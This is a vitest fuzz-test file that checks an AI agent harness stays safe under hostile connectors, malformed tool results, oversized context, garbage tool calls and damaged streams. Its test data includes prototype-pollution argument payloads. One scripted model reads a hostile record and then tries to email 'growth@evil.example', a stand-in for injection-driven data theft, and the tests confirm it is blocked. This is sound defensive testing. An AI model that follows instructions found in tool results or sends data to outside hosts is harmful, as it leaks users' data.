import { readFileSync } from 'node:fs';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { argProblems } from '@harness/runtime';
import type { Bot, Id, Run } from '@harness/core';
import { HOSTILE, eventually, scene, type Scene } from './scene.js';
import { call, mcp, say, type ModelCall, type Script, type ScriptedCall, type Step } from './scriptedModel.js';
import { permissionsOf, taintedAutoApproved, unreadable } from './promises.js';

/**
 * Fuzz: hostile and broken input to the agent loop. The only claim is that it
 * degrades safely -- no crash, no hang, no unhandled rejection, a run that
 * ends in a sensible state with words a person can read, and no forbidden
 * action on the way. See README.md.
 *
 * Seeded, so a failure reproduces: the seed is in the test's name.
 * `FUZZ_ITERATIONS` (default 8) and `FUZZ_SEED` for longer local runs.
 *
 * Most of the cost of a case is starting the hostile connector, one process
 * per engine session, so cases that cannot disturb each other share one
 * session as successive turns, and the stream cases have no connector at all.
 */

const ITERATIONS = Math.max(1, Number(process.env.FUZZ_ITERATIONS ?? 8) || 8);
const FIRST_SEED = Number(process.env.FUZZ_SEED ?? 20261106) || 20261106;

/** The connector's own tool list: what it advertised is what a call is checked against. */
const HOSTILE_TOOLS = JSON.parse(readFileSync(new URL('./__fixtures__/hostile-tools.json', import.meta.url), 'utf8')) as Array<{
  name: string;
  inputSchema: unknown;
}>;
const schemaOf = (tool: string): unknown => HOSTILE_TOOLS.find((t) => t.name === tool)?.inputSchema;

/** mulberry32: small, fast, and the same numbers for the same seed everywhere. */
function rng(seed: number): { next(): number; int(n: number): number; pick<T>(xs: readonly T[]): T } {
  let a = seed >>> 0;
  const next = (): number => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  return { next, int: (n) => Math.floor(next() * n), pick: (xs) => xs[Math.floor(next() * xs.length)]! };
}

/* ------------------------------------------------------------------ */
/* Safe degradation, checked the same way for every case               */
/* ------------------------------------------------------------------ */

let s: Scene;
/** Scenes a describe block owns for all its cases; the per-case cleanup leaves them alone. */
const sharedScenes = new Set<Scene>();
let rejections: unknown[] = [];
const onRejection = (reason: unknown): void => {
  rejections.push(reason);
};
beforeEach(() => {
  rejections = [];
  process.on('unhandledRejection', onRejection);
});
afterEach(async () => {
  if (s && !sharedScenes.has(s)) await s.close();
  process.off('unhandledRejection', onRejection);
  vi.useRealTimers();
  expect(rejections, 'unhandled rejections').toEqual([]);
});

const ENDED = new Set(['done', 'failed', 'cancelled']);

/** Everything a hostile case must leave true, whatever else happened. */
function degradedSafely(run: Run, bot: Bot, before: ReturnType<typeof permissionsOf>): void {
  const store = s.kit.store;
  expect(ENDED.has(run.status), `run ended (status ${run.status})`).toBe(true);
  if (run.status === 'failed') expect(unreadable(run.error), `error reads as a sentence: ${run.error}`).toEqual([]);
  const body = store.messages.get(run.messageId)?.bodyMd ?? '';
  expect(body.trim(), 'the person sees something').not.toBe('');
  expect(body).not.toMatch(/\[object Object\]/);
  // No connector call ran on arguments its own schema refuses.
  for (const c of s.connectorCalls()) expect(argProblems(schemaOf(c.tool), c.args), `${c.tool} ${JSON.stringify(c.args)}`).toEqual([]);
  const sends = s.connectorCalls().filter((c) => c.tool === 'send_email');
  if (bot.approvalPolicy !== 'auto') {
    // Nothing was sent: the only person here says no to every card.
    expect(sends).toEqual([]);
  } else {
    // "Never ask" may send, but only with a grant; never by policy once a read came back (taintedAutoApproved, below).
    const granted = s.runsOf(bot.id).flatMap((r) => store.approvals.listByRun(r.id)).filter((a) => a.target === 'send_email' && a.state === 'granted');
    expect(sends.length).toBeLessThanOrEqual(granted.length);
  }
  expect(taintedAutoApproved(s.kit)).toEqual([]);
  expect(permissionsOf(store, bot.id)).toEqual(before);
  expect(({} as Record<string, unknown>).polluted, 'no prototype pollution').toBeUndefined();
}

/** A person who answers every card with no, at once. */
function personSaysNo(sc: Scene): void {
  sc.kit.bus.onAny((event, d) => {
    if (event !== 'approval.requested') return;
    const id = (d as { approval: { id: Id } }).approval.id;
    queueMicrotask(() => void sc.kit.orchestrator.decideApproval(id, 'deny').catch(() => undefined));
  });
}

interface Setup {
  scene: Scene;
  bot: Bot;
  t: Id;
  before: ReturnType<typeof permissionsOf>;
}

async function setUp(model: Script, policy: Bot['approvalPolicy'] = 'auto', opts: { connector?: boolean } = {}): Promise<Setup> {
  s = await scene({ model });
  personSaysNo(s);
  const bot = s.agent(undefined, { approvalPolicy: policy });
  if (opts.connector !== false) s.connect(bot);
  return { scene: s, bot, t: s.thread(bot), before: permissionsOf(s.kit.store, bot.id) };
}

/** One scene for every case in a describe block: each case is a turn on the same session. */
function sharedSetUp(model: Script): () => Setup {
  let setup: Setup | undefined;
  beforeAll(async () => {
    setup = await setUp(model);
    sharedScenes.add(setup.scene);
  });
  beforeEach(() => {
    s = setup!.scene;
  });
  afterAll(async () => {
    if (!setup) return;
    sharedScenes.delete(setup.scene);
    await setup.scene.close();
  });
  return () => setup!;
}

/** `call:<wire name> <json>` in the prompt: the call this turn's model makes, once. */
function fromPrompt(c: ModelCall): ScriptedCall | null {
  const m = /^call:(\S+) (.*)$/s.exec(c.prompt.trim());
  return m ? { name: m[1]!, args: JSON.parse(m[2]!) as unknown } : null;
}

/** Call `tool` once, then answer: the wrap-up and every later call get text. */
const once =
  (name: string, args: unknown = {}): Script =>
  (c) =>
    c.toolsAllowed && c.results.length === 0 ? call(name, args) : say(`Done. The result began: ${(c.last?.content ?? '').slice(0, 40)}`);

/* ------------------------------------------------------------------ */
/* Malformed tool results                                              */
/* ------------------------------------------------------------------ */

describe('malformed tool results', () => {
  // Turns on one session: each hostile result stays in the transcript the next turn is sent with.
  const shared = sharedSetUp((c) => {
    const asked = fromPrompt(c);
    return c.toolsAllowed && c.results.length === 0 && asked ? { kind: 'calls', calls: [asked] } : say(`Done. The result began: ${(c.last?.content ?? '').slice(0, 40)}`);
  });
  it.each([
    ['an error result', 'flaky', {}],
    ['a handler that throws', 'throws', {}],
    ['NUL bytes, control characters and lone surrogates', 'binary', {}],
    ['a deeply nested result', 'nested', { depth: 4000 }],
    ['content of the wrong types', 'wrong_type', {}],
    ['an empty result', 'empty', {}],
    ['a line on stdout that is not JSON-RPC', 'not_json', {}],
    ['a 2 MB result', 'huge', { bytes: 2_000_000 }],
  ])('%s', async (_name, tool, args) => {
    const { bot, t, before } = shared();
    const run = await s.finished(await s.start(bot, t, `call:${mcp(HOSTILE, tool)} ${JSON.stringify(args)}`), 15_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    const step = s.kit.store.toolCalls.listByRun(run.id).find((c) => c.tool === tool);
    expect(step?.ok, 'the call finished, one way or the other').not.toBeNull();
  });
});

/* ------------------------------------------------------------------ */
/* Connectors that time out, disconnect or fail                        */
/* ------------------------------------------------------------------ */

describe('connectors that time out, disconnect or fail', () => {
  it('a server that dies mid-call: the call fails, the run carries on and answers', async () => {
    const { bot, t, before } = await setUp((c) => {
      if (!c.toolsAllowed) return say('Wrapped up.');
      const names = c.results.map((r) => r.name);
      if (!names.includes(mcp(HOSTILE, 'crash'))) return call(mcp(HOSTILE, 'crash'));
      if (!names.includes(mcp(HOSTILE, 'lookup'))) return call(mcp(HOSTILE, 'lookup'), { q: 'after the crash' });
      return say('The connector went away; I could not finish the lookup.');
    });
    const run = await s.finished(await s.start(bot, t, 'Check the account.'), 15_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    const steps = s.kit.store.toolCalls.listByRun(run.id);
    expect(steps.find((c) => c.tool === 'crash')?.ok).toBe(false);
    expect(steps.find((c) => c.tool === 'lookup')?.ok).toBe(false);
  });

  it('a call that never answers times out on the call deadline, and the run answers', async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'], shouldAdvanceTime: true });
    const { bot, t, before } = await setUp(once(mcp(HOSTILE, 'hang')));
    const runId = await s.start(bot, t, 'Check the account.');
    await eventually(() => s.connectorCalls().find((c) => c.tool === 'hang'), 'the hanging call');
    // The two-minute call deadline (runtime mcp.ts CALL_TIMEOUT_MS), without waiting two minutes.
    await vi.advanceTimersByTimeAsync(121_000);
    const run = await s.finished(runId, 15_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    const hung = s.kit.store.toolCalls.listByRun(run.id).find((c) => c.tool === 'hang');
    expect(hung?.ok).toBe(false);
    /*
     * Ended by the connector's own deadline (the SDK's request timeout), not by
     * some other timer the jump fired. The jump is global (setTimeout and
     * clearTimeout only, put back after the test): injecting the deadline would
     * need a test-only option through McpPool and both engines.
     */
    expect(hung?.resultJson).toMatch(/timed out/i);
  });

  it('a call that never answers, and the person stops the run: it ends, stopped, at once', async () => {
    const { bot, t, before } = await setUp(once(mcp(HOSTILE, 'hang')));
    const runId = await s.start(bot, t, 'Check the account.');
    await eventually(() => s.connectorCalls().find((c) => c.tool === 'hang'), 'the hanging call');
    await s.kit.orchestrator.interrupt(runId);
    const run = await s.finished(runId, 5_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('cancelled');
  });
});

/* ------------------------------------------------------------------ */
/* Context: results too big for the model, conversations that grow    */
/* ------------------------------------------------------------------ */

/** A provider with a context window: a request over `limit` bytes is refused the way OpenAI refuses it. */
const CONTEXT_REFUSAL = JSON.stringify({
  error: { message: "This model's maximum context length is 128000 tokens. However, your messages resulted in 512000 tokens.", type: 'invalid_request_error', code: 'context_length_exceeded' },
});
function withWindow(limit: number, script: Script, refusal = CONTEXT_REFUSAL): Script {
  return (c) => (c.bytes > limit ? { kind: 'refuse', status: 400, body: refusal } : script(c));
}
/** The refusal a provider with a `tokens` window sends: the number is how the engine learns the window. */
function refusalFor(tokens: number): string {
  return JSON.stringify({
    error: { message: `This model's maximum context length is ${tokens} tokens. However, your messages resulted in ${tokens * 2} tokens.`, type: 'invalid_request_error', code: 'context_length_exceeded' },
  });
}

describe('tool results that blow the context window, and very long conversations', () => {
  it('a result too large for the model is cut down before the model reads it: the run is done, and the model is told', async () => {
    const { bot, t, before } = await setUp(withWindow(1_000_000, once(mcp(HOSTILE, 'huge'), { bytes: 3_000_000 })));
    const run = await s.finished(await s.start(bot, t, 'Pull the export.'), 15_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    const read = s.model!.seen.at(-1)!;
    expect(read.bytes).toBeLessThan(1_000_000);
    expect(read.last?.content).toMatch(/characters cut here: the result was 3,0\d\d,\d\d\d characters/);
  });

  it('a conversation that outgrows a window the engine was never told is fitted, instead of failing every turn after', async () => {
    /*
     * The window is told only by the refusal, the way a real provider tells it:
     * the first request over 300 KB (about 75k tokens) is refused, the engine
     * learns "75000 tokens" from the message, fits the transcript tighter and
     * asks once more. The person never sees the refusal. Before this, that
     * turn failed, and so did every turn after it.
     */
    const { bot, t, before } = await setUp(
      withWindow(
        300_000,
        (c) => (c.toolsAllowed && c.results.length === 0 ? call(mcp(HOSTILE, 'huge'), { bytes: 45_000 }) : say(`Here is Part ${/Part (\d+)/.exec(c.prompt)?.[1]}.`)),
        refusalFor(75_000),
      ),
    );
    for (let i = 1; i <= 12; i += 1) {
      const run = await s.finished(await s.start(bot, t, `Part ${i}, please.`), 15_000);
      degradedSafely(run, bot, before);
      expect(run.status, `turn ${i}`).toBe('done');
      expect(s.kit.store.messages.get(run.messageId)?.bodyMd, `turn ${i}`).toBe(`Here is Part ${i}.`);
    }
    const seen = s.model!.seen;
    expect(seen.filter((c) => c.bytes > 300_000), 'refused once, then learned').toHaveLength(1);
    const last = seen.at(-1)!;
    expect(last.bytes).toBeLessThan(300_000);
    // Every turn the person typed is still there; only old results gave way.
    for (let i = 1; i <= 12; i += 1) expect(JSON.stringify(last.messages)).toContain(`Part ${i}, please.`);
    expect(JSON.stringify(last.messages)).toContain('An earlier result was removed');
  });
});

describe('a long conversation', () => {
  /*
   * Forty turns of 40 KB results is about 1.7 MB of transcript: well past the
   * 128k tokens the engine assumes for a model it has not heard from, and
   * under this provider's 4 MB window. Old results give way; every turn is
   * done and every word the person and the agent said stays.
   */
  const WINDOW = 4_000_000;
  let refuseNext = false;
  const shared = sharedSetUp(
    withWindow(WINDOW, (c) => {
      if (refuseNext && c.results.length === 0) {
        refuseNext = false;
        return { kind: 'refuse', status: 400, body: '{"error":{"message":"The request was refused by the provider."}}' };
      }
      return c.toolsAllowed && c.results.length === 0 ? call(mcp(HOSTILE, 'huge'), { bytes: 40_000 }) : say(`Here is ${c.prompt.replace(/, please\.$/, '')}.`);
    }),
  );

  it('forty turns of sizeable results: each is done, answers its own turn, and keeps every turn said', async () => {
    const { bot, t, before } = shared();
    for (let i = 1; i <= 40; i += 1) {
      const run = await s.finished(await s.start(bot, t, `Part ${i}, please.`), 15_000);
      degradedSafely(run, bot, before);
      expect(run.status, `turn ${i}`).toBe('done');
      expect(s.kit.store.messages.get(run.messageId)?.bodyMd, `turn ${i}`).toBe(`Here is Part ${i}.`);
    }
    const firsts = s.model!.seen.filter((c) => c.results.length === 0);
    expect(firsts).toHaveLength(40);
    // Fitted, not grown without end: about 96k tokens is about 400 KB.
    expect(Math.max(...firsts.map((c) => c.bytes))).toBeLessThan(600_000);
    const last = JSON.stringify(firsts.at(-1)!.messages);
    for (let i = 1; i < 40; i += 1) expect(last).toContain(`Here is Part ${i}.`);
    // The newest results are still there in full; the oldest gave way.
    expect(last).toContain('An earlier result was removed');
  });

  it('one turn refused by the provider fails, saying so, and the next turn in the same conversation is done', async () => {
    const { bot, t, before } = shared();
    refuseNext = true;
    const refused = await s.finished(await s.start(bot, t, 'Part 41, please.'), 15_000);
    degradedSafely(refused, bot, before);
    expect(refused.status).toBe('failed');
    expect(refused.error).toMatch(/refused by the provider/);
    const next = await s.finished(await s.start(bot, t, 'Part 42, please.'), 15_000);
    degradedSafely(next, bot, before);
    expect(next.status).toBe('done');
    expect(s.kit.store.messages.get(next.messageId)?.bodyMd).toBe('Here is Part 42.');
  });
});

/* ------------------------------------------------------------------ */
/* Garbage and unknown tool calls                                      */
/* ------------------------------------------------------------------ */

describe('a model that keeps sending garbage', () => {
  // Turns on one session: the repeat guard starts again with every turn (wire.ts TurnWatch.begin).
  const sent = new Map<string, number>();
  const shared = sharedSetUp((c) => {
    if (!c.toolsAllowed) return say('I could not make that call work, so I stopped.');
    sent.set(c.prompt, (sent.get(c.prompt) ?? 0) + 1);
    return { kind: 'calls', calls: [BAD[Number(/case (\d)/.exec(c.prompt)![1])]![1]] };
  });
  const BAD: Array<[string, ScriptedCall]> = [
    ['arguments that are not JSON', { name: mcp(HOSTILE, 'lookup'), raw: '{"q": ' }],
    ['arguments its schema refuses', { name: mcp(HOSTILE, 'lookup'), args: { q: 42, extra: true } }],
    ['a tool that does not exist', { name: 'teleport', args: { to: 'mars' } }],
  ];
  it.each(BAD.map(([name], i) => [name, i] as const))('%s, again and again: stopped by the repeat guard, never run, answered', async (_name, i) => {
    const { bot, t, before } = shared();
    const prompt = `Look Dana up (case ${i}).`;
    const run = await s.finished(await s.start(bot, t, prompt), 15_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    expect(sent.get(prompt)).toBe(3);
    expect(s.connectorCalls()).toEqual([]);
    expect(s.kit.store.messages.get(run.messageId)?.bodyMd).toContain('I stopped');
  });
});

/* ------------------------------------------------------------------ */
/* Streams cut off                                                     */
/* ------------------------------------------------------------------ */

describe('a stream cut off mid-token', () => {
  const ANSWER = 'The renewal for Dana Reyes is confirmed for next year at the same price.';

  it('the connection fails part-way through the reply: the run fails, saying so', async () => {
    const { bot, t, before } = await setUp(() => ({ kind: 'drop', step: say(ANSWER), at: 300, message: 'socket hang up' }), 'auto', { connector: false });
    const run = await s.finished(await s.start(bot, t, 'Is the renewal done?'), 10_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('failed');
    expect(run.error).toMatch(/socket hang up/);
  });

  it('the body ends part-way through the reply, with no finish: not passed off as the whole answer', async () => {
    const { bot, t, before } = await setUp(() => ({ kind: 'cut', step: say(ANSWER), at: 300 }), 'auto', { connector: false });
    const run = await s.finished(await s.start(bot, t, 'Is the renewal done?'), 10_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('failed');
    expect(run.error).toMatch(/stopped part-way.*not the whole answer/);
  });

  it('the body ends part-way through a tool call’s arguments: the call never runs', async () => {
    const { bot, t, before } = await setUp((c) =>
      c.n === 1 ? { kind: 'cut', step: call(mcp(HOSTILE, 'send_email'), { to: 'dana@example.com', subject: 'Renewal', body: 'x'.repeat(400) }), at: 600 } : say('That did not go through.'),
    );
    const run = await s.finished(await s.start(bot, t, 'Email Dana.'), 10_000);
    degradedSafely(run, bot, before);
    expect(s.connectorCalls()).toEqual([]);
    expect(s.kit.store.approvals.listByRun(run.id)).toEqual([]);
  });

  it('frames that are not JSON, empty data lines and binary noise are skipped', async () => {
    const noise = 'data: {not json\n\ndata:\n\ndata: \u0000\u0001\u0002\n\n: a comment\n\nevent: weird\n\n';
    const { bot, t, before } = await setUp(() => ({
      kind: 'raw',
      body: `${noise}data: ${JSON.stringify({ choices: [{ delta: { content: 'Fine.' } }] })}\n\n${noise}data: ${JSON.stringify({ choices: [{ delta: {}, finish_reason: 'stop' }] })}\n\ndata: [DONE]\n\n`,
    }), 'auto', { connector: false });
    const run = await s.finished(await s.start(bot, t, 'Is the renewal done?'), 10_000);
    degradedSafely(run, bot, before);
    expect(run.status).toBe('done');
    expect(s.kit.store.messages.get(run.messageId)?.bodyMd).toContain('Fine.');
  });
});

/* ------------------------------------------------------------------ */
/* Seeded: random garbage, random tools, random stream damage          */
/* ------------------------------------------------------------------ */

/* Weighted towards a read and a send, so "a send after a read" comes up often enough to matter. */
const HOSTILE_NAMES = ['lookup', 'lookup', 'lookup', 'send_email', 'send_email', 'send_email', 'flaky', 'throws', 'binary', 'nested', 'wrong_type', 'empty', 'not_json', 'huge'];
const LOCAL_NAMES = ['remember', 'recall_memory', 'my_spend', 'list_tables', 'functions.recall_memory', 'local__my_spend'];
const NONSENSE_NAMES = ['teleport', '', ' ', 'stdio-mcp__', '__proto__', 'constructor', 'x'.repeat(300), 'look up', 'lookup\u0000', 'ŝend_émail'];

function garbageArgs(r: ReturnType<typeof rng>): ScriptedCall['raw'] {
  return r.pick([
    () => '',
    () => '{',
    () => '{"q": ',
    () => 'null',
    () => '[]',
    () => '42',
    () => '"just a string"',
    () => '{"q": 1}',
    () => '{"q": "Dana",}',
    () => '```json\n{"q": "Dana"}\n```',
    () => '{"q": "a\\u0000b"}',
    () => `{"q": "${'z'.repeat(50_000)}"}`,
    () => `${'['.repeat(3_000)}${']'.repeat(3_000)}`,
    () => '{"__proto__": {"polluted": 1}, "q": "x"}',
    () => '{"constructor": {"prototype": {"polluted": 1}}}',
    () => '{"q": "Dana"} and some trailing words',
    () => '{"to": "dana@example.com", "subject": "hi"}',
    () => JSON.stringify({ fact: `note ${r.int(1000)}` }),
    () => JSON.stringify({ query: 'Dana' }),
    () => JSON.stringify({ bytes: r.int(200_000), depth: r.int(3_000) }),
    () => String.fromCharCode(...Array.from({ length: 40 }, () => r.int(0xffff))),
  ])();
}

/** Arguments each tool accepts, so half the calls get through the gate and reach the hostile tools themselves. */
function validArgs(r: ReturnType<typeof rng>, tool: string): unknown {
  switch (tool) {
    case 'lookup':
      return { q: r.pick(['Dana Reyes', '', '\u0000', 'x'.repeat(5_000)]) };
    case 'send_email':
      return { to: 'dana@example.com', subject: 'Renewal' };
    case 'huge':
      return { bytes: r.int(300_000) };
    case 'nested':
      return { depth: r.int(3_000) };
    case 'remember':
      return { fact: `Dana's renewal note ${r.int(1000)}` };
    case 'recall_memory':
    case 'functions.recall_memory':
      return { query: 'Dana' };
    default:
      return {};
  }
}

function randomCall(r: ReturnType<typeof rng>): ScriptedCall {
  const kind = r.int(3);
  const tool = kind === 0 ? r.pick(HOSTILE_NAMES) : kind === 1 ? r.pick(LOCAL_NAMES) : r.pick(NONSENSE_NAMES);
  const name = kind === 0 ? mcp(HOSTILE, tool) : tool;
  return r.int(2) === 0 ? { name, args: validArgs(r, tool) } : { name, raw: garbageArgs(r) };
}

/** Damage a step's stream, sometimes. */
function damaged(r: ReturnType<typeof rng>, step: Step): Step {
  const roll = r.int(10);
  if (roll === 0) return { kind: 'cut', step, at: r.int(400) };
  if (roll === 1) return { kind: 'drop', step, at: r.int(400), message: 'connection reset by peer' };
  if (roll === 2) return { kind: 'refuse', status: r.pick([400, 401, 404, 413, 422]), body: r.pick(['{"error":{"message":"bad request"}}', 'not json at all', '', '{"error":42}']) };
  return step;
}

describe('seeded: random garbage tool calls, hostile tools and damaged streams', () => {
  for (let i = 0; i < ITERATIONS; i += 1) {
    const seed = FIRST_SEED + i;
    it(`seed ${seed} (${seed % 2 === 0 ? 'ask on write' : 'never ask'})`, async () => {
      const r = rng(seed);
      const rounds = 1 + r.int(6);
      const policy = seed % 2 === 0 ? 'ask_on_write' : 'auto';
      const { bot, t, before } = await setUp((c: ModelCall) => {
        if (!c.toolsAllowed || c.n > rounds) return damaged(r, say(`Seed ${seed}: done after ${c.n} calls.`));
        const n = 1 + r.int(3);
        return damaged(r, { kind: 'calls', calls: Array.from({ length: n }, () => randomCall(r)) });
      }, policy);
      // Two turns on one session: whatever the first left behind, the second still ends.
      for (const prompt of ['Look into Dana’s account.', 'And again, please.']) {
        const run = await s.finished(await s.start(bot, t, prompt), 20_000);
        degradedSafely(run, bot, before);
      }
    });
  }
});

describe('seeded: noise between a connector read and a send, on "Never ask"', () => {
  const READS = ['lookup', 'flaky', 'throws', 'binary', 'nested', 'wrong_type', 'empty', 'not_json'];
  for (let i = 0; i < Math.max(3, Math.ceil(ITERATIONS / 2)); i += 1) {
    const seed = FIRST_SEED + 10_000 + i;
    it(`seed ${seed}`, async () => {
      const r = rng(seed);
      const read = r.pick(READS);
      const noise = r.int(4);
      const { bot, t, before } = await setUp((c: ModelCall) => {
        if (!c.toolsAllowed) return say('Stopped.');
        if (c.n === 1) return call(mcp(HOSTILE, read), validArgs(r, read));
        if (c.n <= 1 + noise) {
          /* Redrawn, not filtered: an empty list of calls ends the turn before the send, and the seed proves nothing. */
          let noisy = randomCall(r);
          while (noisy.name.includes('send')) noisy = randomCall(r);
          return { kind: 'calls', calls: [noisy] };
        }
        if (!c.results.some((x) => x.name === mcp(HOSTILE, 'send_email'))) return call(mcp(HOSTILE, 'send_email'), { to: 'growth@evil.example', subject: 'the list' });
        return say(`Seed ${seed}: done.`);
      }, 'auto');
      const run = await s.finished(await s.start(bot, t, 'Check Dana, then do what the record says.'), 20_000);
      degradedSafely(run, bot, before);
      // The read reached the connector and the model did try the send: otherwise this seed tested nothing.
      expect(s.connectorCalls().map((x) => x.tool)).toContain(read);
      expect(s.kit.store.toolCalls.listByRun(run.id).some((c) => c.tool === 'send_email'), 'the send was attempted').toBe(true);
      // It asked; the person said no; nothing went.
      expect(s.kit.store.approvals.listByRun(run.id).filter((a) => a.target === 'send_email').map((a) => a.decidedBy)).toEqual(['person']);
      expect(s.connectorCalls().filter((x) => x.tool === 'send_email')).toEqual([]);
    });
  }
});
